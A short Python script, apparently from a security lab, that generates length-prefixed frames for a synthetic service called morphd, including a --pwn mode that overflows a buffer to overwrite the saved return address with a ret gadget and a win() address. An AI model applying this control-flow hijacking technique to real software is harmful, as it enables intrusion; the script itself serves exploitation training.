#!/usr/bin/env python3
"""Generate a morphd frame. Synthetic lab trigger, not a weapon.

Usage:
  python3 trigger.py --len 480 --fill A > trigger.bin
  python3 trigger.py --pwn 300 > exploit.bin     # needs offsets from build.sh
"""

import argparse
import struct
import sys


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--len", type=int, default=480, help="declared length (payload bytes)")
    ap.add_argument("--fill", default="A")
    ap.add_argument("--pwn", type=int, default=0, help="offset to saved RIP (nopt build)")
    ap.add_argument("--win", type=lambda x: int(x, 0), default=0, help="win() address")
    ap.add_argument("--ret", type=lambda x: int(x, 0), default=0, help="ret gadget (alignment)")
    args = ap.parse_args()

    if args.pwn:
        payload = b"A" * args.pwn
        if args.ret:
            payload += struct.pack("<Q", args.ret)
        payload += struct.pack("<Q", args.win)
        body = payload
    else:
        body = (args.fill.encode() or b"A") * args.len

    if len(body) > 0xFFFF:
        sys.exit("payload too large for a 16-bit length field")
    sys.stdout.buffer.write(struct.pack(">H", len(body)) + body)


if __name__ == "__main__":
    main()
